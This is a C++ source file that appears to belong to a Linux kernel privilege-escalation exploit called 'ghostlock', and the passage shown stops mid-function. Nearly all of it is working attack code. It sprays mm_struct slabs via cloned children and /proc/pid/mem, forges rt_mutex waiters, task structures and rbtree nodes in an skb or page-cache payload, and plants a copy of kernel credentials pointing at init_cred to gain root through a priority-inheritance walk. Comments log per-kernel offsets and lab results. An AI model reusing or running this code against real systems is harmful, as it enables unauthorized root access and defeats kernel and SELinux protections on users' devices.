#include "common.h"
#include "kernel/runtime_struct_offsets.h"

#include <array>
#include <string_view>
#include "route/route_policy.hpp"
#include "session/exploit_session.hpp"
#include "support/native_resource.hpp"
#include "kernel/target.h"
#include "kernelsnitch/kernelsnitch.h"

/* Session aliases kept from the preprocessor era: the attack statements were
 * written with these short names, and references preserve every call site
 * without the macro. */
namespace {
    auto &ks = ghostlock::session::g_exploit_session.heap.snitch;
    auto &mm_objs_per_slab = ghostlock::session::g_exploit_session.heap.mm_objs_per_slab;
    auto &reclaim_sv = ghostlock::session::g_exploit_session.heap.current.reclaim.fd;
    auto &prepare_ctx = ghostlock::session::g_exploit_session.heap.prepare;
    auto &spray_ctx = ghostlock::session::g_exploit_session.heap.spray;
    auto &pre_ctx = ghostlock::session::g_exploit_session.heap.pre;
    auto &post_ctx = ghostlock::session::g_exploit_session.heap.post;
    auto &child_leak = ghostlock::session::g_exploit_session.heap.leak_child;

    /* The skb buffer is reallocated on every prepare pass, so the pointer is
     * read at each use instead of being bound once. */
    unsigned char *skb_buf() {
        return ghostlock::session::g_exploit_session.heap.skb_buffer.get();
    }
} // namespace

namespace ghostlock::support {
    static const profile::kernel_offsets *profile_values(void) {
        return session::g_exploit_session.profile.values();
    }

    static long long ms_since(const struct timespec *t0) {
        return static_cast<long long>(runtime_time::runtime_elapsed_ms(t0));
    }

    /* Persist stage-boundary diagnostics before a kernel panic or filesystem
     * rollback can discard buffered lines. Unsupported fsync targets are ignored. */
    void log_sync(void) {
        fflush(stdout);
        (void) fsync(STDOUT_FILENO);
    }

    [[noreturn]] void fail_stop_dirty_race(const char *reason,
                                           int32_t error_number) noexcept {
        pr_error("terminal dirty race: %s errno=%d; stopping native process\n",
                 reason ? reason : "unknown", error_number);
        log_sync();
        syscall(SYS_exit_group, 70);
        __builtin_unreachable();
    }

    void read_first_line(const char *path, char *buf, size_t len) {
        if (!len) {
            return;
        }
        snprintf(buf, len, "unreadable");
        support::UniqueFd fd(open(path, O_RDONLY | O_CLOEXEC));
        if (!fd.valid()) {
            return;
        }
        const ssize_t n = read(fd.get(), buf, len - 1);
        const int32_t saved_errno = errno;
        fd.reset();
        if (n <= 0) {
            errno = saved_errno;
            snprintf(buf, len, "unreadable");
            return;
        }
        buf[n] = 0;
        buf[strcspn(buf, "\r\n")] = 0;
    }

    void log_startup_context(void) {
        std::array < char, 256 > attr{};
        std::array < char, 32 > enforce{};
        std::array < char, 4096 > status{};
        std::array < char, 160 > limits{};
        snprintf(limits.data(), limits.size(),
                 "NoNewPrivs=? Seccomp=? Seccomp_filters=?");
        read_first_line("/proc/self/attr/current", attr.data(), attr.size());
        read_first_line("/sys/fs/selinux/enforce", enforce.data(), enforce.size());
        support::UniqueFd fd(open("/proc/self/status", O_RDONLY | O_CLOEXEC));
        if (fd.valid()) {
            const ssize_t n = read(fd.get(), status.data(), status.size() - 1);
            if (n > 0) {
                status[static_cast<size_t>(n)] = 0;
                const std::array<const char *, 3> names = {
                    "NoNewPrivs:", "Seccomp:", "Seccomp_filters:"
                };
                std::array < std::array < char, 32 >, 3 > values = {
                    {
                        std::array < char, 32 >{"?"},
                        std::array < char, 32 >{"?"},
                        std::array < char, 32 >{"?"},
                    }
                };
                const std::string_view status_view(status.data(), static_cast<size_t>(n));
                for (size_t i = 0; i < names.size(); i++) {
                    const size_t at = status_view.find(names[i]);
                    if (at == std::string_view::npos) continue;
                    std::string_view rest =
                            status_view.substr(at + strlen(names[i]));
                    const size_t first = rest.find_first_not_of("\t ");
                    if (first == std::string_view::npos) {
                        values[i][0] = 0;
                        continue;
                    }
                    rest.remove_prefix(first);
                    size_t len = rest.find_first_of("\r\n");
                    if (len == std::string_view::npos) len = rest.size();
                    if (len >= values[i].size()) {
                        len = values[i].size() - 1;
                    }
                    memcpy(values[i].data(), rest.data(), len);
                    values[i][len] = 0;
                }
                snprintf(limits.data(), limits.size(), "NoNewPrivs=%s Seccomp=%s "
                         "Seccomp_filters=%s", values[0].data(), values[1].data(),
                         values[2].data());
            }
        }
        struct timespec boot;
        SYSCHK(clock_gettime(CLOCK_BOOTTIME, &boot));
        double boot_ms =
                static_cast<double>(boot.tv_sec) * 1000.0 + static_cast<double>(boot.tv_nsec) / 1e6;
        pr_success("startup context pid=%d uid=%u euid=%u gid=%u egid=%u "
                   "boot_ms=%.0f attr=%s enforce=%s\n",
                   getpid(), getuid(), geteuid(), getgid(), getegid(), boot_ms,
                   attr.data(), enforce.data());
        pr_success("startup limits pid=%d %s\n", getpid(), limits.data());
        pr_success("build config pid=%d label=%s slide=pselect main=pselect\n",
                   getpid(), kernel::BUILD_VARIANT_LABEL);
        pr_success("p0 profile pid=%d phys_offset=%016llx kernel_phys_load=%016llx "
                   "delta=%016llx slide_logger=%016llx bootid_data=%016llx "
                   "init_task=%016llx root_tg=%016llx sysctl_bootid=%016llx\n",
                   getpid(), (unsigned long long) session::g_exploit_session.addresses.phys_offset,
                   (unsigned long long) session::g_exploit_session.addresses.phys_load(),
                   (unsigned long long) (session::g_exploit_session.addresses.phys_load() -
                                         session::g_exploit_session.addresses.phys_offset),
                   (unsigned long long) ghostlock::profile::slide_nfulnl_logger(),
                   (unsigned long long) ghostlock::profile::slide_random_boot_id_data(),
                   (unsigned long long) ghostlock::profile::slide_init_task(),
                   (unsigned long long) ghostlock::profile::slide_root_task_group(),
                   (unsigned long long) ghostlock::profile::slide_sysctl_bootid());
    }

    void disable_rseq_for_thread(void) {
        return;
    }

    long futex_op(uint32_t *uaddr, int32_t op, uint32_t val,
                  const void *timeout_or_value, uint32_t *uaddr2,
                  uint32_t val3) {
        return syscall(SYS_futex, uaddr, op, val, timeout_or_value, uaddr2, val3);
    }

    long sched_setattr_tid(int32_t tid, int32_t nice_value) {
        kernel::local_sched_attr attr;
        memset(&attr, 0, sizeof(attr));
        attr.size = sizeof(attr);
        attr.sched_policy = 3; /* SCHED_BATCH — nice change triggers PI walk (pi=true) */
        attr.sched_nice = nice_value;
        errno = 0;
        long ret = syscall(274, tid, &attr, 0);
        if (ret != 0) {
            pr_error("sched_setattr(%d,BATCH,nice=%d) ret=%ld errno=%d\n", tid, nice_value, ret, errno);
        }
        return ret;
    }

    void init_p0_profile(void) {
        pr_info("p0 kernel_phys_load=%016llx delta=%016llx\n",
                (unsigned long long) session::g_exploit_session.addresses.phys_load(),
                (unsigned long long) (session::g_exploit_session.addresses.phys_load() -
                                      session::g_exploit_session.addresses.phys_offset));
    }

    void put64(unsigned char *p, size_t off, uint64_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    void put32(unsigned char *p, size_t off, uint32_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    static int32_t fill_profile_cred_copy(unsigned char *p, size_t off) {
        const profile::kernel_offsets *v = profile_values();
        if (!v || !v->credential.copy_size || v->credential.copy_size > kernel::ORDER3_SIZE ||
            v->credential.usage_offset + sizeof(uint32_t) > v->credential.copy_size ||
            v->credential.caps_offset + v->credential.caps_count * sizeof(uint64_t) >
            v->credential.copy_size) {
            pr_error("credential copy profile is incomplete\n");
            return 0;
        }
        unsigned char *c = p + off;
        memset(c, 0, v->credential.copy_size);
        put32(c, v->credential.usage_offset, v->credential.usage_value);
        for (uint32_t i = 0; i < v->credential.caps_count; i++) {
            put64(c, v->credential.caps_offset + i * sizeof(uint64_t), v->credential.caps_value);
        }

        const std::array<uint32_t, 4> ref_offsets = {
            v->credential.ref0_offset, v->credential.ref1_offset,
            v->credential.ref2_offset, v->credential.ref3_offset,
        };
        const std::array<uint64_t, 4> ref_images = {
            v->credential.ref0_image, v->credential.ref1_image,
            v->credential.ref2_image, v->credential.ref3_image,
        };
        if (v->credential.ref_count > ref_offsets.size()) {
            pr_error("credential reference count %u exceeds the %zu slots\n",
                     v->credential.ref_count, ref_offsets.size());
            return 0;
        }
        for (size_t i = 0; i < v->credential.ref_count; i++) {
            if (ref_offsets[i] + sizeof(uint64_t) > v->credential.copy_size) {
                pr_error("credential reference %zu exceeds configured copy size\n", i);
                return 0;
            }
            put64(c, ref_offsets[i],
                  session::g_exploit_session.addresses.data_alias(ref_images[i]));
        }
        return 1;
    }

    pid_t clone_child(void) {
        pid_t child = static_cast<pid_t>(SYSCHK(syscall(SYS_clone, SIGCHLD, nullptr, nullptr, nullptr, 0)));
        if (child == 0) {
            SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
            if (getppid() == 1) {
                _exit(0);
            }
            kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
            for (;;) {
                pause();
            }
        }
        return child;
    }

    pid_t clone_leak_child(void) {
        pid_t child = static_cast<pid_t>(SYSCHK(syscall(SYS_clone, SIGCHLD, nullptr, nullptr, nullptr, 0)));
        if (child == 0) {
            ghostlock::kernelsnitch::context_find_collisions(ks);
            exit(0);
        }
        return child;
    }

    int32_t open_memfd(pid_t child) {
        std::array < char, 64 > path{};
        snprintf(path.data(), path.size(), "/proc/%d/mem", child);
        return SYSCHK(open(path.data(), O_RDONLY));
    }

    void kill_child(pid_t child) {
        if (child <= 0) {
            return;
        }
        SYSCHK(kill(child, SIGKILL));
        SYSCHK(waitpid(child, nullptr, 0));
    }

    void close_reclaim_sockets(void) {
        session::g_exploit_session.heap.current.destroy();
    }

    int32_t quarantine_reclaim_sockets(void) {
        return session::g_exploit_session.heap.current.move_to(session::g_exploit_session.heap.quarantine,
                                                               memory::PayloadPageState::Quarantined);
    }

    void release_quarantined_reclaim_sockets(void) {
        session::g_exploit_session.heap.quarantine.destroy();
    }

    Status stash_prebuilt_page(void) {
        return session::g_exploit_session.heap.current.move_to(session::g_exploit_session.heap.prebuilt,
                                                               memory::PayloadPageState::Prebuilt);
    }

    Status activate_prebuilt_page(void) {
        if (!session::g_exploit_session.heap.prebuilt.has_reclaim()) return false;
        close_reclaim_sockets();
        return session::g_exploit_session.heap.prebuilt.move_to(session::g_exploit_session.heap.current,
                                                                memory::PayloadPageState::Current);
    }

    void discard_prebuilt_page(void) {
        session::g_exploit_session.heap.prebuilt.destroy();
    }

    void cleanup_page_prepare_state(void) {
        memory::close_ctx_memfds(&prepare_ctx);
        memory::close_ctx_memfds(&spray_ctx);
        memory::close_ctx_memfds(&pre_ctx);
        memory::close_ctx_memfds(&post_ctx);
        if (session::g_exploit_session.heap.leak_memfd.get() > 0) {
            session::g_exploit_session.heap.leak_memfd.reset();
        }
        memory::free_ctx_storage(&prepare_ctx);
        memory::free_ctx_storage(&spray_ctx);
        memory::free_ctx_storage(&pre_ctx);
        memory::free_ctx_storage(&post_ctx);
        /* Design L: an alias-mode mapping has no kernel references that
         * outlive the route, so the explicit release here is safe (called
         * only from prepare entry/failure paths, never route-inflight). */
        session::g_exploit_session.alias.destroy();
        session::g_exploit_session.heap.skb_buffer.reset();
    }

    int32_t clone_memfd(void) {
        pid_t child = clone_child();
        int32_t fd = open_memfd(child);
        kill_child(child);
        return fd;
    }

    void prepare_ctxs(void) {
        prepare_ctx.childs.assign(8 * mm_objs_per_slab, 0);
        prepare_ctx.memfds.assign(8 * mm_objs_per_slab, 0);

        spray_ctx.childs.assign((1 + kernel::MM_PARTIALS) * mm_objs_per_slab, 0);
        spray_ctx.memfds.assign((1 + kernel::MM_PARTIALS) * mm_objs_per_slab, 0);

        pre_ctx.childs.assign(mm_objs_per_slab - 1, 0);
        pre_ctx.memfds.assign(mm_objs_per_slab - 1, 0);

        post_ctx.childs.assign(mm_objs_per_slab, 0);
        post_ctx.memfds.assign(mm_objs_per_slab, 0);
    }

    int32_t prepare_skb_payload(uintptr_t base, const memory::WriteRequest *request) {
        memset(skb_buf(), 0, kernel::SKB_SEND_SIZE);

        const bool tcp_layout = route::route_capability(
            session::g_exploit_session.profile,
            [](auto policy) { return std::decay_t<decltype(policy)>::tcp_payload_layout; });
        long long payload_delta = tcp_layout ? 0 : kernel::SKB_DATA_DELTA;
        size_t chunk_bias = tcp_layout ? 0xe80 : static_cast<size_t>(kernel::SKB_FRAG_BIAS);
        size_t fake_task_off = tcp_layout ? kernel::TCP_FAKE_TASK_OFF : static_cast<size_t>(kernel::FAKE_TASK_OFF);

        uintptr_t payload_base = base + static_cast<uintptr_t>(payload_delta);

        (session::g_exploit_session.heap.current.fake_lock) = payload_base + kernel::LOCK_OFF;
        (session::g_exploit_session.heap.current.fake_w0) = payload_base + kernel::W0_OFF;
        (session::g_exploit_session.heap.current.fake_task) = payload_base + fake_task_off;
        uintptr_t default_fops = payload_base + kernel::FOPS_TABLE_OFF;
        uintptr_t credential_fops =
                payload_base + (tcp_layout ? kernel::TCP_CRED_COPY_OFF : kernel::CRED_COPY_OFF);
        memory::PayloadWriteLayout write_layout = payload_write_layout(
            request, base, default_fops, credential_fops,
            session::g_exploit_session.addresses.
            data_alias(session::g_exploit_session.addresses.init_cred_image_addr()));
        (session::g_exploit_session.heap.current.fake_parent) = write_layout.parent;
        (session::g_exploit_session.heap.current.fake_right) = write_layout.right;
        (session::g_exploit_session.heap.current.fake_left) = write_layout.left;
        (session::g_exploit_session.heap.current.fake_fops) = write_layout.fops;

        uintptr_t write_pc = (session::g_exploit_session.heap.current.fake_parent);
        uintptr_t write_right = (session::g_exploit_session.heap.current.fake_right);
        uintptr_t write_left = (session::g_exploit_session.heap.current.fake_left);
        /* Direct-map aliases (data_addr) resolve to the same physical pages and are
         * dereferenceable on every SoC — the tcp route already uses ghostlock::profile::slide_init_task()
         * the same way for the on-stack waiter (upstream U01-D). */
        uint64_t waiter_task = ghostlock::profile::slide_init_task();
        uint64_t task_group = ghostlock::profile::slide_root_task_group();
        uint64_t pi_top_task = ghostlock::profile::slide_init_task();

        const profile::kernel_offsets *v = profile_values();
        int32_t compact = session::g_exploit_session.profile.has_compact_waiter();
        /* 4.19 keeps the 5.x compact rb_node waiter but moves prio to 0x40 and
         * drops wake_state; usage moves behind the wider thread_info. */
        const bool legacy_waiter_layout = v && v->meta.kernel_major == 4;

        for (size_t chunk = 0; chunk < kernel::SKB_SEND_SIZE; chunk += kernel::ORDER3_SIZE) {
            unsigned char *p = skb_buf() + chunk + chunk_bias;

            put32(p, kernel::LOCK_OFF + 0x00, 0);
            put64(p, kernel::LOCK_OFF + 0x08, (session::g_exploit_session.heap.current.fake_w0));
            put64(p, kernel::LOCK_OFF + 0x10, (session::g_exploit_session.heap.current.fake_w0));
            put64(p, kernel::LOCK_OFF + 0x18, (session::g_exploit_session.heap.current.fake_task) | 1);

            if (compact) {
                /* Design M (iovstack): tree_entry.pc = 1 (root NEGRO, parent
                 * NULL). Convención rbtree: RB_RED=0, RB_BLACK=1 (bit0 del
                 * pc) — la v18.15/b2-M escribía 2 creyéndolo negro; 2 es
                 * ROJO con padre NULL, y el insert-fixup de ____rb_insert
                 * (lib/rbtree.c) sube con gparent = pc crudo = 2 → deref
                 * 0x12 (bites #18/#19, repro S1-v3/v-c, lab v18.18d §2).
                 * Con pc=1 el guard rb_is_black(parent) corta el fixup:
                 * el insert completa (stale rojo bajo raíz negra), el walk
                 * llega a [11] y dispara el STORE LANDED. El erase-relink
                 * legacy no cambia: root_swap depende de parent==0
                 * (pc & ~3 == 0), no del bit de color. Ver
                 * root_port/data/walk-craft-audit-b2m.md §2 y el replay de
                 * la sesión v18.18d en handoff.md. rb_left = 0 y
                 * pc≠parent: enqueue_pi no toca fake_task. prio > 120
                 * mantiene el gate del erase. */
                put64(p, kernel::W0_OFF + 0x00, 1); /* tree_entry.rb_parent_color (RB_BLACK) */
                put64(p, kernel::W0_OFF + 0x08, 0); /* tree_entry.rb_right */
                put64(p, kernel::W0_OFF + 0x10, 0); /* tree_entry.rb_left */
                (void) encode_compact_waiter(
                    {
                        reinterpret_cast<std::byte *>(p + kernel::W0_OFF),
                        memory::kCompactWaiterBytes
                    },
                    *request, write_layout);
                put64(p, kernel::W0_OFF + 0x30, waiter_task); /* task */
                put64(p, kernel::W0_OFF + 0x38, (session::g_exploit_session.heap.current.fake_lock)); /* lock */
                if (legacy_waiter_layout) {
                    /* 4.19 waiter: prio@0x40, no wake_state; leaving 0x44
                     * untouched keeps deadline's low half zero as planted. */
                    put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_PRIO_OFF_419,
                          kernel::FAKE_WAITER_PRIO);
                    put64(p, kernel::W0_OFF + 0x48, 0); /* deadline */
                } else {
                    put32(p, kernel::W0_OFF + 0x40, 0); /* wake_state */
                    put32(p, kernel::W0_OFF + 0x44, kernel::FAKE_WAITER_PRIO); /* prio */
                    put64(p, kernel::W0_OFF + 0x48, 0); /* deadline */
                    put64(p, kernel::W0_OFF + 0x50, 0); /* ww_ctx */
                }
            } else {
                /* 6.6 rt_mutex_waiter with rb_node tree/pi_tree */
                put64(p, kernel::W0_OFF + 0x00, 1);
                put64(p, kernel::W0_OFF + 0x08, 0);
                put64(p, kernel::W0_OFF + 0x10, 0);
                put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_TREE_PRIO_OFF, kernel::FAKE_WAITER_PRIO);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_TREE_DEADLINE_OFF, 0);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00, write_pc);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, write_right);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, write_left);
                put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_PRIO_OFF, kernel::FAKE_WAITER_PRIO);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_DEADLINE_OFF, 0);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_TASK_OFF, waiter_task);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_LOCK_OFF,
                      (session::g_exploit_session.heap.current.fake_lock));
                put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_WAKE_STATE_OFF, 0);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_WW_CTX_OFF, 0);
            }

            /* Use runtime offsets for 6.1 compact; target.h constants for 6.6. */
            uint32_t ft_prio_off = compact
                                       ? v->task.prio
                                       : ghostlock::profile::fake_task_prio_off();
            uint32_t ft_nprio_off = compact
                                        ? v->task.normal_prio
                                        : ghostlock::profile::fake_task_normal_prio_off();
            uint32_t ft_tg_off = compact
                                     ? v->task.sched_task_group
                                     : ghostlock::profile::fake_task_task_group_off();
            uint32_t ft_pi_lock_off = compact
                                          ? v->task.pi_lock
                                          : ghostlock::profile::fake_task_pi_lock_off();
            uint32_t ft_pi_wait_off = compact
                                          ? v->task.pi_waiters
                                          : ghostlock::profile::fake_task_pi_waiters_off();
            uint32_t ft_pi_top_off = compact
                                         ? v->task.pi_top_task
                                         : ghostlock::profile::fake_task_pi_top_task_off();
            uint32_t ft_pi_blocked_off = compact
                                             ? v->task.pi_blocked_on
                                             : ghostlock::profile::fake_task_pi_blocked_on_off();

            /* 4.19: usage@0x68 behind the wider thread_info; put_task_struct on
             * the fake task must decrement the planted count, not a random word. */
            put32(p, fake_task_off + (legacy_waiter_layout
                                          ? static_cast<size_t>(kernel::FAKE_TASK_USAGE_OFF_419)
                                          : static_cast<size_t>(kernel::FAKE_TASK_USAGE_OFF)),
                  0x100);
            put32(p, fake_task_off + ft_prio_off, kernel::FAKE_TASK_PRIO);
            put32(p, fake_task_off + ft_nprio_off, kernel::FAKE_TASK_PRIO);
            put32(p, fake_task_off + ft_pi_lock_off, 0);
            /* Empty PI waiters avoid tree rebalancing during reinsertion. */
            put64(p, fake_task_off + ft_pi_wait_off, 0);
            put64(p, fake_task_off + ft_pi_wait_off + 0x08, 0);
            put64(p, fake_task_off + ft_tg_off, task_group);
            put64(p, fake_task_off + ft_pi_top_off, pi_top_task);
            put64(p, fake_task_off + ft_pi_blocked_off, 0);

            put64(p, kernel::RIGHT_OFF + 0x00, (session::g_exploit_session.heap.current.fake_parent));
            put64(p, kernel::RIGHT_OFF + 0x08, 0);
            put64(p, kernel::RIGHT_OFF + 0x10, 0);

            put64(p, kernel::LEFT_OFF + 0x00, (session::g_exploit_session.heap.current.fake_parent));
            put64(p, kernel::LEFT_OFF + 0x08, 0);
            put64(p, kernel::LEFT_OFF + 0x10, 0);

            if (write_layout.needs_credential_copy &&
                !fill_profile_cred_copy(p, tcp_layout ? kernel::TCP_CRED_COPY_OFF : kernel::CRED_COPY_OFF)) {
                return 0;
            }
        }
        return 1;
    }

    /* Design L (alias-delivery, data/alias-delivery-plan.md, approved by the
     * owner 2026-12-24): the PI walk only needs a fake_lock in kernel memory
     * whose CONTENT we own. Instead of recycling the leaked mm slab page
     * through the buddy/frag delivery (15 bites, every one with the walk
     * reading stale content), the craft is written into the page-cache page
     * of our own census.data — mlock'd by the holder, phys measured per-boot
     * by the census phase A — and the pselect arms with fake_lock = linear
     * alias of that phys: the SAME alias arithmetic and the SAME mapping the
     * kernel itself uses for the page (proven in vivo by every census). No
     * leak/snitch, no churn/witness, no closes, no reclaim sends: the whole
     * frag-delivery failure surface disappears. The store still lands on the
     * separate benign census page (profile target), so the holder's LANDED
     * detector stays intact; the craft page's first qword remains 0 (LOCK
     * spinlock = 0 by trylock design). Legacy path: untouched (absent field).
     */
    static uintptr_t prepare_alias_kernel_page(
        const memory::WriteRequest *request) {
        struct timespec t_alias;
        clock_gettime(CLOCK_MONOTONIC, &t_alias);
        /* Release the previous attempt's sockets and mapping; the mapping is
         * re-acquired per attempt and its page-cache content rewritten below
         * (deterministic re-arm, mirroring the legacy skb buffer rebuild). */
        close_reclaim_sockets();
        session::g_exploit_session.alias.destroy();

        const profile::kernel_offsets *v = profile_values();
        const uint64_t craft_phys =
                session::g_exploit_session.craft_page_phys.value_or(0);
        /* Range/alignment were already validated at profile resolution
         * (ResolvedAddresses::init_for_soc rejects with EINVAL); kept as belt
         * and suspenders because prepare_good_kernel_page retries here. */
        if (!request || !craft_phys ||
            (craft_phys & (static_cast<uint64_t>(kernel::KS_PAGE_SIZE) - 1)) != 0) {
            pr_warning("[alias] craft_page_phys missing or misaligned\n");
            return 0;
        }
        const auto alias =
                session::g_exploit_session.addresses.phys_alias_checked(
                    static_cast<uintptr_t>(craft_phys));
        if (!alias) {
            pr_warning("[alias] craft phys %llx has no linear alias\n",
                       static_cast<unsigned long long>(craft_phys));
            return 0;
        }
        const uintptr_t craft_alias = alias->value();

        /* census.data lives in the same home dir as the iomem dump
         * (attack::apply_iomem_cache). The holder keeps the pages mlock'd; we
         * map at least the craft page (off 0) and the benign store target
         * (off 0x1000) per the plan. */
        std::array<char, 320> path{};
        snprintf(path.data(), path.size(), "%s/census.data",
                 config::runtime_config_snapshot().home_dir.c_str());
        support::UniqueFd fd(open(path.data(), O_RDWR | O_CLOEXEC));
        if (!fd.valid()) {
            pr_warning("[alias] open %s failed errno=%d\n", path.data(), errno);
            return 0;
        }
        struct stat st {};
        const constexpr off_t kMinCensusBytes =
                3 * static_cast<off_t>(kernel::KS_PAGE_SIZE);
        if (fstat(fd.get(), &st) != 0 || st.st_size < kMinCensusBytes) {
            pr_warning("[alias] census.data too small (%lld bytes)\n",
                       st.st_size > 0 ? static_cast<long long>(st.st_size) : -1LL);
            return 0;
        }
        const size_t map_len = 3 * static_cast<size_t>(kernel::KS_PAGE_SIZE);
        void *map = mmap(nullptr, map_len, PROT_READ | PROT_WRITE, MAP_SHARED,
                         fd.get(), 0);
        if (map == MAP_FAILED) {
            pr_warning("[alias] mmap census.data failed errno=%d\n", errno);
            return 0;
        }
        auto unmap_on_exit = make_scope_exit([&]() noexcept {
            if (map) {
                (void) munmap(map, map_len);
                map = nullptr;
            }
        });
        /* Belt and suspenders: the holder already pins the pages (PHYS2
         * stable); our own mlock keeps the mapping resident without it. */
        if (mlock(map, map_len) != 0) {
            pr_warning("[alias] mlock failed errno=%d (holder pin carries the "
                       "phys)\n", errno);
        }

        const bool compact = session::g_exploit_session.profile.has_compact_waiter();
        memory::AliasCraftInputs inputs{};
        inputs.craft_alias = craft_alias;
        const std::optional<uint64_t> w2_cred_raw =
                v ? v->misc.w2_cred_raw : std::nullopt;
        inputs.init_cred_alias = w2_cred_raw
                                         ? static_cast<uintptr_t>(*w2_cred_raw)
                                         : session::g_exploit_session.addresses.data_alias(
                                               session::g_exploit_session.addresses.init_cred_image_addr());
        /* W1-v6 restore write: the backend issues a Credential-mode request
         * aimed at w1_restore_target_raw; carry its dedicated kernel-pointer
         * value (byte3==0) through the same layout.right slot instead of
         * init_cred. */
        if (request && v && v->misc.w1_restore_target_raw &&
            v->misc.w1_restore_value_raw &&
            request->target ==
                    static_cast<uintptr_t>(*v->misc.w1_restore_target_raw) &&
            *v->misc.w1_restore_value_raw != 0) {
            inputs.init_cred_alias =
                    static_cast<uintptr_t>(*v->misc.w1_restore_value_raw);
        }
        /* v18.21 (bisect v18.20): kernel_phys_load is NOT kernel-attested and
         * is WRONG in vivo (2/2 boots, probe-s2 zero variant WFE-wedge) — any
         * image-phys alias (init_task/init_cred/root_task_group) is a pointer
         * to random DRAM. Every fake-task-pointer field gets fake_task (this
         * craft page): the walk's rt_mutex_setprio early-bail (core.c:3801,
         * pi_top_task == pi_task && prio == p->prio) fires with prio 120
         * planted, and the chain ends at [12] with pi_blocked_on = 0. This is
         * the probe-proven configuration (probe_s2 "full", v18.20 §8: walk
         * completes with LANDED in vivo, 3 triggers clean). init_cred_alias
         * stays for the W2 credential layout (unused by W1; W2 must
         * re-derive it before flying). */
        inputs.waiter_task = craft_alias + memory::kAliasFakeTaskPageOff;
        inputs.task_group = craft_alias + memory::kAliasFakeTaskPageOff;
        inputs.pi_top_task = craft_alias + memory::kAliasFakeTaskPageOff;
        /* Same task-offset selection as prepare_skb_payload: profile offsets
         * for the compact layout, target.h defaults otherwise. */
        inputs.ft_prio_off = compact
                                 ? v->task.prio
                                 : static_cast<uint32_t>(ghostlock::profile::fake_task_prio_off());
        inputs.ft_nprio_off = compact
                                  ? v->task.normal_prio
                                  : static_cast<uint32_t>(ghostlock::profile::fake_task_normal_prio_off());
        inputs.ft_tg_off = compact
                               ? v->task.sched_task_group
                               : static_cast<uint32_t>(ghostlock::profile::fake_task_task_group_off());
        inputs.ft_pi_lock_off = compact
                                    ? v->task.pi_lock
                                    : static_cast<uint32_t>(ghostlock::profile::fake_task_pi_lock_off());
        inputs.ft_pi_wait_off = compact
                                    ? v->task.pi_waiters
                                    : static_cast<uint32_t>(ghostlock::profile::fake_task_pi_waiters_off());
        inputs.ft_pi_top_off = compact
                                   ? v->task.pi_top_task
                                   : static_cast<uint32_t>(ghostlock::profile::fake_task_pi_top_task_off());
        inputs.ft_pi_blocked_off = compact
                                       ? v->task.pi_blocked_on
                                       : static_cast<uint32_t>(ghostlock::profile::fake_task_pi_blocked_on_off());
        inputs.compact = compact;
        inputs.legacy_waiter_layout = v->meta.kernel_major == 4;
        inputs.fake_task_prio =
                static_cast<uint32_t>(kernel::FAKE_TASK_PRIO);
        inputs.fake_waiter_prio =
                static_cast<uint32_t>(kernel::FAKE_WAITER_PRIO);

        std::array<unsigned char, kernel::KS_PAGE_SIZE> page{};
        memory::PayloadWriteLayout layout{};
        if (!memory::build_alias_craft_page(page.data(), page.size(), *request,
                                            inputs, &layout)) {
            pr_warning("[alias] craft page build rejected (geometry does not "
                       "fit the page)\n");
            return 0;
        }
        memcpy(map, page.data(), page.size());

        memory::PayloadPage &current = session::g_exploit_session.heap.current;
        current.base = craft_alias;
        current.fake_lock = craft_alias + memory::kAliasLockPageOff;
        current.fake_w0 = craft_alias + memory::kAliasW0PageOff;
        current.fake_task = craft_alias + memory::kAliasFakeTaskPageOff;
        current.fake_parent = layout.parent;
        current.fake_right = layout.right;
        current.fake_left = layout.left;
        current.fake_fops = layout.fops;
        current.state = memory::PayloadPageState::Current;

        /* Ownership transfer: the mapping must outlive the route (the walk
         * reads it through the alias); the scope-exit above no-ops from here,
         * release happens at the next prepare / HeapContext::init / process
         * end — the same lifetime contract as the payload skb buffer. */
        session::g_exploit_session.alias.fd = std::move(fd);
        session::g_exploit_session.alias.map = map;
        session::g_exploit_session.alias.len = map_len;
        map = nullptr;

        pr_info("[alias] craft page phys=%llx alias=%016zx +%lldms\n",
                static_cast<unsigned long long>(craft_phys),
                craft_alias, ms_since(&t_alias));
        return craft_alias;
    }

    /* TODO(CPP07-OWNER): partial prepare failure injection still needs a
     * syscall-level fault-injection framework; the ownership refactor itself is
     * complete (CPP12h). Completion: add the framework, cover the early-exit
     * paths, then delete this comment and the residual row. */
    uintptr_t prepare_kernel_page(const memory::WriteRequest *request) {
        /* Design L dispatch: a session craft_page_phys (wire key
         * "kernel"."craft_page_phys", parked by main()) selects the
         * alias-delivery branch above (no leak/snitch/churn/closes/sends);
         * absence keeps the legacy path below byte-for-byte. */
        if (session::g_exploit_session.craft_page_phys) {
            return prepare_alias_kernel_page(request);
        }
        struct timespec t_spray;
        clock_gettime(CLOCK_MONOTONIC, &t_spray);
        /* Release every userspace reference from the preceding write before the
         * context arrays are replaced. Keeping the final post-spray memfd pinned
         * leaked one mm_struct per stage and progressively poisoned later sprays. */
        close_reclaim_sockets();
        cleanup_page_prepare_state();
        mm_objs_per_slab = kernel::ORDER3_SIZE /
                           session::g_exploit_session.profile.mm_struct_stride(kernel::MM_STRUCT_SZ);
        prepare_ctxs();

        session::g_exploit_session.heap.skb_buffer = std::make_unique<unsigned char[]>(kernel::SKB_SEND_SIZE);
        memset(skb_buf(), 0x41, kernel::SKB_SEND_SIZE);

        for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
            prepare_ctx.childs[i] = clone_child();
            prepare_ctx.memfds[i] = open_memfd(prepare_ctx.childs[i]);
        }

